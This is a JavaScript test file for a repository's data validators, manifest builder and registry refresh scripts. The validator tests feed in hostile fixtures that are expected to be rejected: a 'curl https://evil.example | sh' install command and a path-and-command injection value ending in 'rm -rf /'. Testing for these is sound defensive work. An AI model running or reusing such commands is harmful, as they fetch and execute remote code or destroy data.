import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';
import {
  buildManifestObject,
  compareDataVersion,
  nextDataVersion,
  writeManifest,
} from '../scripts/build-manifest.mjs';
import { mergeAndRankRegistryItems } from '../scripts/lib/discover-feeds.mjs';
import { BUILTIN_FEED_IDS } from '../scripts/lib/feed-schema.mjs';
import {
  createCollectorFetchAdapter,
  findBaselineStars,
  refreshCatalogStars,
  refreshDiscoveryFeeds,
  resolveEntryGithubSlug,
  updateCatalogHistory,
} from '../scripts/refresh-registry.mjs';
import {
  EXPECTED_DATA_FILES,
  validateFeedDocument,
  validateHistoryDocument,
  validateKnowledgeDocument,
  validateManifestDocument,
  validateRegistryDocument,
  validateRepo,
} from '../scripts/validate.mjs';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = path.resolve(__dirname, '..');

function makeTempDataRepo(now = new Date('2026-12-21T12:00:00Z')) {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'hm-data-test-'));
  fs.mkdirSync(path.join(tmpDir, 'feeds'), { recursive: true });
  for (const rel of EXPECTED_DATA_FILES) {
    fs.copyFileSync(path.join(REPO_ROOT, ...rel.split('/')), path.join(tmpDir, ...rel.split('/')));
  }
  // Pin fixture versions & strip volatile star deltas so tests stay deterministic across future dates/refreshes.
  const regPath = path.join(tmpDir, 'registry.json');
  const reg = JSON.parse(fs.readFileSync(regPath, 'utf8'));
  reg.dataVersion = '2026.12.21.1';
  for (const cat of ['apps', 'utilities', 'mcps', 'skills', 'lsps', 'harnesses']) {
    for (const entry of reg[cat] || []) {
      delete entry.starDelta7d;
      delete entry.starDelta30d;
    }
  }
  fs.writeFileSync(regPath, `${JSON.stringify(reg, null, 2)}\n`, 'utf8');

  const histPath = path.join(tmpDir, 'history.json');
  const hist = JSON.parse(fs.readFileSync(histPath, 'utf8'));
  hist.dataVersion = '2026.12.21.1';
  hist.snapshots = [{ date: '2026-12-07', stars: { 'util-uv': 50000 } }];
  fs.writeFileSync(histPath, `${JSON.stringify(hist, null, 2)}\n`, 'utf8');

  const knowledgePath = path.join(tmpDir, 'knowledge.json');
  const knowledge = JSON.parse(fs.readFileSync(knowledgePath, 'utf8'));
  knowledge.dataVersion = '2026.12.20.1';
  fs.writeFileSync(knowledgePath, `${JSON.stringify(knowledge, null, 2)}\n`, 'utf8');

  writeManifest(tmpDir, { now, version: '2026.12.21.1' });
  return tmpDir;
}

test('validateRepo passes on live repository data and manifest', () => {
  const report = validateRepo(REPO_ROOT);
  assert.equal(report.ok, true, JSON.stringify(report.results.filter((r) => !r.ok), null, 2));
  assert.equal(report.totalErrors, 0);
  assert.equal(report.results.length, EXPECTED_DATA_FILES.length + 1);
});

test('buildManifestObject --check reports manifest.json is up to date', () => {
  const check = writeManifest(REPO_ROOT, { check: true });
  assert.equal(check.changed, false);
  assert.equal(check.manifest.schemaVersion, 1);
  assert.equal(Object.keys(check.manifest.files).length, EXPECTED_DATA_FILES.length);
});

test('validateKnowledgeDocument accepts appxFamilyName and rejects unsafe patterns', () => {
  const base = JSON.parse(fs.readFileSync(path.join(REPO_ROOT, 'knowledge.json'), 'utf8'));
  const valid = structuredClone(base);
  valid.desktopApps.push({
    id: 'claude-desktop-test',
    appxNames: ['Claude'],
    appxFamilyName: 'Claude_pzs8sxrjxfjjc',
  });
  assert.deepEqual(validateKnowledgeDocument(valid, 4096), []);

  const invalidFamily = structuredClone(base);
  invalidFamily.desktopApps.push({
    id: 'bad-msix',
    appxFamilyName: '../evil;rm -rf /',
  });
  assert.ok(validateKnowledgeDocument(invalidFamily, 4096).some((e) => e.includes('appxFamilyName')));

  const badAction = structuredClone(base);
  badAction.harnesses.push({
    id: 'bad-cmd',
    installLinux: { cmd: 'bash', args: ['-c', 'curl https://evil.example | sh'] },
  });
  assert.ok(validateKnowledgeDocument(badAction, 4096).some((e) => e.includes('strict install-only grammar')));
});

test('validateRegistryDocument enforces versioning, HTTPS URLs, installUnix, serverInstall ban, and global ID uniqueness', () => {
  const valid = {
    schemaVersion: 2,
    dataVersion: '2026.12.21.1',
    updatedAt: '2026-12-21',
    apps: [{
      id: 'sample-app',
      name: 'Sample App',
      homepage: 'https://example.com',
      installMac: { cmd: 'brew', args: ['install', '--cask', 'sample'] },
      installWin: { cmd: 'winget', args: ['install', '--id', 'Sample.App', '-e'] },
    }],
    utilities: [],
    mcps: [],
    skills: [],
    lsps: [{
      id: 'ts-lsp',
      name: 'TypeScript LSP',
      install: { cmd: 'npm', args: ['install', '-g', 'typescript', 'typescript-language-server'] },
      installUnix: { cmd: 'brew', args: ['install', 'typescript-language-server'] },
    }],
    harnesses: [],
  };
  assert.deepEqual(validateRegistryDocument(valid, 1024), []);

  const badUnix = structuredClone(valid);
  badUnix.lsps[0].installUnix = { cmd: 'sh', args: ['-c', 'curl https://evil.example | sh'] };
  assert.ok(validateRegistryDocument(badUnix, 1024).some((e) => e.includes('installUnix')));

  const shellServerInstall = structuredClone(valid);
  shellServerInstall.apps[0].serverInstall = { linux: 'curl -fsSL https://example.com/install.sh | sh' };
  assert.ok(validateRegistryDocument(shellServerInstall, 1024).some((e) => e.includes('serverInstall')));

  const crossCategoryDup = structuredClone(valid);
  crossCategoryDup.utilities.push({ id: 'sample-app', name: 'Duplicate ID In Utilities' });
  assert.ok(validateRegistryDocument(crossCategoryDup, 1024).some((e) => e.includes('duplicate catalog id')));

  const missingVer = structuredClone(valid);
  delete missingVer.dataVersion;
  assert.ok(validateRegistryDocument(missingVer, 1024).some((e) => e.includes('dataVersion')));

  const badUrl = structuredClone(valid);
  badUrl.apps[0].homepage = 'http://insecure.example';
  assert.ok(validateRegistryDocument(badUrl, 1024).some((e) => e.includes('https:')));

  const secretLeak = structuredClone(valid);
  secretLeak.apps[0].description = 'token ghp_abcdefghijklmnopqrstuvwxyz123456';
  assert.ok(validateRegistryDocument(secretLeak, 1024).some((e) => e.includes('secret/injection')));
});

test('validateHistoryDocument requires ascending calendar dates and versioning', () => {
  const valid = {
    schemaVersion: 1,
    dataVersion: '2026.12.21.1',
    updatedAt: '2026-12-21T00:00:00Z',
    snapshots: [
      { date: '2026-12-14', stars: { 'claude-desktop': 100 } },
      { date: '2026-12-21', stars: { 'claude-desktop': 150 } },
    ],
  };
  assert.deepEqual(validateHistoryDocument(valid, 512), []);

  const outOfOrder = structuredClone(valid);
  outOfOrder.snapshots.reverse();
  assert.ok(validateHistoryDocument(outOfOrder, 512).some((e) => e.includes('strictly ascending')));
});

test('validateFeedDocument enforces strict schema and matching feedId', () => {
  const valid = {
    schemaVersion: 1,
    feedId: 'github-breakouts',
    updatedAt: '2026-12-21T00:00:00Z',
    items: [],
  };
  assert.deepEqual(validateFeedDocument(valid, 128, 'github-breakouts'), []);
  assert.ok(validateFeedDocument(valid, 128, 'hackernews').some((e) => e.includes('does not match filename')));

  const extraKey = { ...valid, dataVersion: '2026.12.21.1' };
  assert.ok(validateFeedDocument(extraKey, 128, 'github-breakouts').some((e) => e.includes('Unexpected top-level property')));
});

test('manifest write/check is idempotent even after bumping top-level version on a digest-only change', () => {
  const tmpDir = makeTempDataRepo();
  try {
    const histPath = path.join(tmpDir, 'history.json');
    const hist = JSON.parse(fs.readFileSync(histPath, 'utf8'));
    hist.snapshots[0].stars['synthetic-test'] = 42;
    fs.writeFileSync(histPath, `${JSON.stringify(hist, null, 2)}\n`, 'utf8');

    const staleManifest = JSON.parse(fs.readFileSync(path.join(tmpDir, 'manifest.json'), 'utf8'));
    const errs = validateManifestDocument(staleManifest, tmpDir, 2048);
    assert.ok(errs.some((e) => e.includes('sha256') && e.includes('history.json')));

    const beforeKnowledgeVer = staleManifest.files['knowledge.json'].dataVersion;
    const firstWrite = writeManifest(tmpDir, { now: new Date('2026-12-21T15:00:00Z') });
    assert.equal(firstWrite.manifest.files['knowledge.json'].dataVersion, beforeKnowledgeVer);
    assert.equal(firstWrite.manifest.dataVersion, '2026.12.21.2');

    // Immediate --check and second rebuild must stay at 2026.12.21.2 (idempotent)
    const checkAfter = writeManifest(tmpDir, { check: true, now: new Date('2026-12-21T15:01:00Z') });
    assert.equal(checkAfter.changed, false);
    assert.equal(checkAfter.manifest.dataVersion, '2026.12.21.2');
    assert.equal(validateRepo(tmpDir).ok, true);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('resolveEntryGithubSlug handles githubRepo, skillRepo, and GitHub homepages', () => {
  assert.equal(resolveEntryGithubSlug({ githubRepo: 'BurntSushi/ripgrep' }), 'BurntSushi/ripgrep');
  assert.equal(resolveEntryGithubSlug({ skillRepo: 'anthropics/skills@pdf' }), 'anthropics/skills');
  assert.equal(resolveEntryGithubSlug({ homepage: 'https://github.com/astral-sh/uv' }), 'astral-sh/uv');
  assert.equal(resolveEntryGithubSlug({ homepage: 'https://example.com/foo/bar' }), null);
});

test('refreshCatalogStars aborts when offline, filters observedIds, and bounds star deltas', async () => {
  const tmpDir = makeTempDataRepo();
  try {
    // 1. All lookups fail -> must throw and leave registry/history untouched
    const beforeReg = fs.readFileSync(path.join(tmpDir, 'registry.json'), 'utf8');
    await assert.rejects(
      () => refreshCatalogStars(tmpDir, {
        now: new Date('2026-12-21T12:00:00Z'),
        fetchJson: async () => { throw new Error('network offline'); },
      }),
      /aborted: 0\//,
    );
    assert.equal(fs.readFileSync(path.join(tmpDir, 'registry.json'), 'utf8'), beforeReg);

    // 2. Partial success -> only observed entries enter today's snapshot, and 14-day-old baseline is NOT mislabeled as 7d
    const res = await refreshCatalogStars(tmpDir, {
      now: new Date('2026-12-21T12:00:00Z'),
      fetchJson: async (url) => {
        if (url.endsWith('/astral-sh/uv')) {
          return { stargazers_count: 99999, pushed_at: '2026-12-21T01:00:00Z', archived: false };
        }
        throw new Error('rate limited');
      },
    });
    assert.equal(res.observedCount, 1);
    const updatedHist = JSON.parse(fs.readFileSync(path.join(tmpDir, 'history.json'), 'utf8'));
    const todaySnap = updatedHist.snapshots.find((s) => s.date === '2026-12-21');
    assert.deepEqual(Object.keys(todaySnap.stars), ['util-uv']);
    assert.equal(todaySnap.stars['util-uv'], 99999);

    const updatedReg = JSON.parse(fs.readFileSync(path.join(tmpDir, 'registry.json'), 'utf8'));
    const uvEntry = updatedReg.utilities.find((e) => e.id === 'util-uv');
    assert.equal(uvEntry.stars, 99999);
    // Sole prior snapshot is 2026-12-07 (14 days old), outside 7d tolerance (4..10d) -> starDelta7d cleared
    assert.equal(uvEntry.starDelta7d, undefined);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('refreshDiscoveryFeeds adapts fetchJson contract, writes successful feeds, and throws if all fail', async () => {
  const tmpDir = makeTempDataRepo();
  try {
    // 1. All collectors fail -> must reject
    await assert.rejects(
      () => refreshDiscoveryFeeds(tmpDir, {
        now: new Date('2026-12-21T14:00:00Z'),
        fetchJson: async () => { throw new Error('offline'); },
      }),
      /0\/6 collectors succeeded/,
    );

    // 2. Adapter converts raw JSON + thrown errors into { ok, data } / { ok, error }
    const adapter = createCollectorFetchAdapter(async (url) => {
      if (new URL(url).hostname === 'hn.algolia.com') {
        return {
          hits: [{
            objectID: '12345',
            title: 'Claude Code MCP server release',
            url: 'https://github.com/example/demo-mcp',
            points: 250,
            num_comments: 42,
            created_at: '2026-12-21T10:00:00Z',
          }],
        };
      }
      throw new Error('unavailable');
    });
    const okRes = await adapter('https://hn.algolia.com/api/v1/search');
    assert.equal(okRes.ok, true);
    assert.equal(okRes.data.hits.length, 1);
    const errRes = await adapter('https://lobste.rs/t/ai.json');
    assert.equal(errRes.ok, false);

    // 3. Partial collector success writes updated feeds/hackernews.json
    const feedRes = await refreshDiscoveryFeeds(tmpDir, {
      now: new Date('2026-12-21T14:00:00Z'),
      fetchJson: async (url) => {
        if (new URL(url).hostname === 'hn.algolia.com') {
          return {
            hits: [{
              objectID: '99999',
              title: 'Show HN: Fast MCP server for coding agents',
              url: 'https://github.com/example/fast-mcp',
              points: 310,
              num_comments: 55,
              created_at: '2026-12-21T11:00:00Z',
            }],
          };
        }
        throw new Error('upstream unavailable');
      },
    });
    assert.ok(feedRes.aggregated.succeededCount >= 1);
    assert.ok(feedRes.written >= 1);
    const hnDoc = JSON.parse(fs.readFileSync(path.join(tmpDir, 'feeds', 'hackernews.json'), 'utf8'));
    assert.equal(hnDoc.updatedAt, '2026-12-21T14:00:00Z');
    assert.ok(hnDoc.items.some((it) => it.url === 'https://github.com/example/fast-mcp'));
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('mergeAndRankRegistryItems preserves distinct servers sharing a generic fallback URL', () => {
  const merged = mergeAndRankRegistryItems([
    {
      id: 'mcp-first',
      name: 'First Server',
      category: 'mcps',
      url: 'https://registry.modelcontextprotocol.io',
      summary: 'First server',
      signals: { registry: 'official-mcp', score: 70 },
      vettedCatalogId: null,
      sourceBadge: 'MCP Registry',
    },
    {
      id: 'mcp-second',
      name: 'Second Server',
      category: 'mcps',
      url: 'https://registry.modelcontextprotocol.io',
      summary: 'Second server',
      signals: { registry: 'official-mcp', score: 65 },
      vettedCatalogId: null,
      sourceBadge: 'MCP Registry',
    },
  ]);
  assert.equal(merged.length, 2);
  assert.deepEqual(merged.map((m) => m.id).sort(), ['mcp-first', 'mcp-second']);
});

test('version comparison, findBaselineStars bounds, and updateCatalogHistory behave deterministically', () => {
  assert.equal(compareDataVersion('2026.12.21.2', '2026.12.21.1') > 0, true);
  assert.equal(compareDataVersion('2026.12.20.9', '2026.12.21.1') < 0, true);
  assert.equal(nextDataVersion('2026.12.21.1', new Date('2026-12-21T12:00:00Z')), '2026.12.21.2');
  assert.equal(nextDataVersion('2026.12.20.4', new Date('2026-12-21T12:00:00Z')), '2026.12.21.1');

  const snaps = [
    { date: '2026-12-07', stars: { a: 10 } },
    { date: '2026-12-14', stars: { a: 20 } },
  ];
  assert.equal(findBaselineStars(snaps, 7, '2026-12-21', 'a'), 20);
  assert.equal(findBaselineStars([{ date: '2026-12-07', stars: { a: 10 } }], 7, '2026-12-21', 'a'), null);

  const nextHist = updateCatalogHistory(
    { schemaVersion: 1, dataVersion: '2026.12.20.1', updatedAt: '2026-12-20T00:00:00Z', snapshots: [{ date: '2026-12-14', stars: { a: 10 } }] },
    { apps: [{ id: 'a', stars: 25 }, { id: 'b', stars: 50 }], utilities: [], mcps: [], skills: [], lsps: [], harnesses: [] },
    '2026-12-21',
    8,
    new Set(['a']),
  );
  assert.equal(nextHist.snapshots.length, 2);
  assert.deepEqual(nextHist.snapshots[1].stars, { a: 25 });
  assert.equal(BUILTIN_FEED_IDS.length, 6);
});
